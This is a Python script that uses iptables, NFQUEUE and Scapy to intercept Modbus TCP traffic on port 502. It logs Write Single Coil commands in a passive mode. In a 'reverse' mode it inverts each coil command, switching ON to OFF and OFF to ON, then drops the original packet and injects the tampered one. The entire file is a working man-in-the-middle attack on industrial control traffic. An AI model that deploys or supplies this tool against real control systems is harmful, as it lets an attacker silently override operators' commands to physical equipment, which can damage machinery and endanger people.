from netfilterqueue import NetfilterQueue as nfq
from scapy.all import *
from scapy.layers.inet import *
import scapy.contrib.modbus as mb
import os
import sys

IFACE = "wlo1"
QUEUE_NUM = 1

# Check command line argument for mode
if len(sys.argv) > 1:
    mode = sys.argv[1].lower()
else:
    mode = "passive"  # default mode

if mode not in ["passive", "reverse"]:
    print("Usage: sudo python3 sniffing_thread.py [passive|reverse]")
    print("  passive: only observe and log packets (default)")
    print("  reverse: invert Write Single Coil commands (ON->OFF, OFF->ON)")
    sys.exit(1)

print(f"[*] Running in {mode.upper()} mode")

def packet_listener(packet):
    try:
        pl = IP(packet.get_payload())
    except Exception:
        packet.accept()
        return

    modified = False
    
    # check if TCP port 502 (Modbus)
    if TCP in pl and (pl[TCP].sport == 502 or pl[TCP].dport == 502):
        try:
            # Scapy 2.5.0 uses ModbusADURequest + ModbusPDU05WriteSingleCoilRequest
            if mb.ModbusADURequest in pl:
                modbus_adu = pl[mb.ModbusADURequest]
                # Correct layer name for Write Single Coil function code 0x05
                if mb.ModbusPDU05WriteSingleCoilRequest in modbus_adu:
                    coil = modbus_adu[mb.ModbusPDU05WriteSingleCoilRequest]
                    addr = coil.outputAddr
                    val = coil.outputValue
                    print(f"[MODBUS] {pl.src} -> {pl.dst} WriteSingleCoil addr={hex(addr)} value={hex(val)}")
                    
                    # Invert coil value if in reverse mode
                    if mode == "reverse":
                        if val == 0xFF00:
                            coil.outputValue = 0x0000
                            modified = True
                            print(f"[INVERT] Changed 0xFF00 (ON) -> 0x0000 (OFF)")
                        elif val == 0x0000:
                            coil.outputValue = 0xFF00
                            modified = True
                            print(f"[INVERT] Changed 0x0000 (OFF) -> 0xFF00 (ON)")
        except Exception as e:
            print(f"[DEBUG] Modbus parsing error: {e}")

    # If modified, drop original and inject modified packet
    if modified:
        # delete checksums and lengths so send() recalculates them
        del pl[IP].len
        del pl[IP].chksum
        del pl[TCP].chksum
        
        # send modified packet and drop the original
        send(pl, iface=IFACE, verbose=False)
        packet.drop()
    else:
        # passthrough: forward original packet unchanged
        packet.accept()

def __setdown():
    os.system(f"sudo iptables -t mangle -D PREROUTING -i {IFACE} -p tcp -j NFQUEUE --queue-num {QUEUE_NUM}")

os.system(f"sudo iptables -t mangle -A PREROUTING -i {IFACE} -p tcp -j NFQUEUE --queue-num {QUEUE_NUM}")
os.system("sudo iptables -L")
queue = nfq()
queue.bind(QUEUE_NUM, packet_listener)

try:
    print(f"[*] Starting packet listener on {IFACE}")
    queue.run()
except KeyboardInterrupt:
    __setdown()
    print("[*] Stopping and cleaning up")
    queue.unbind()
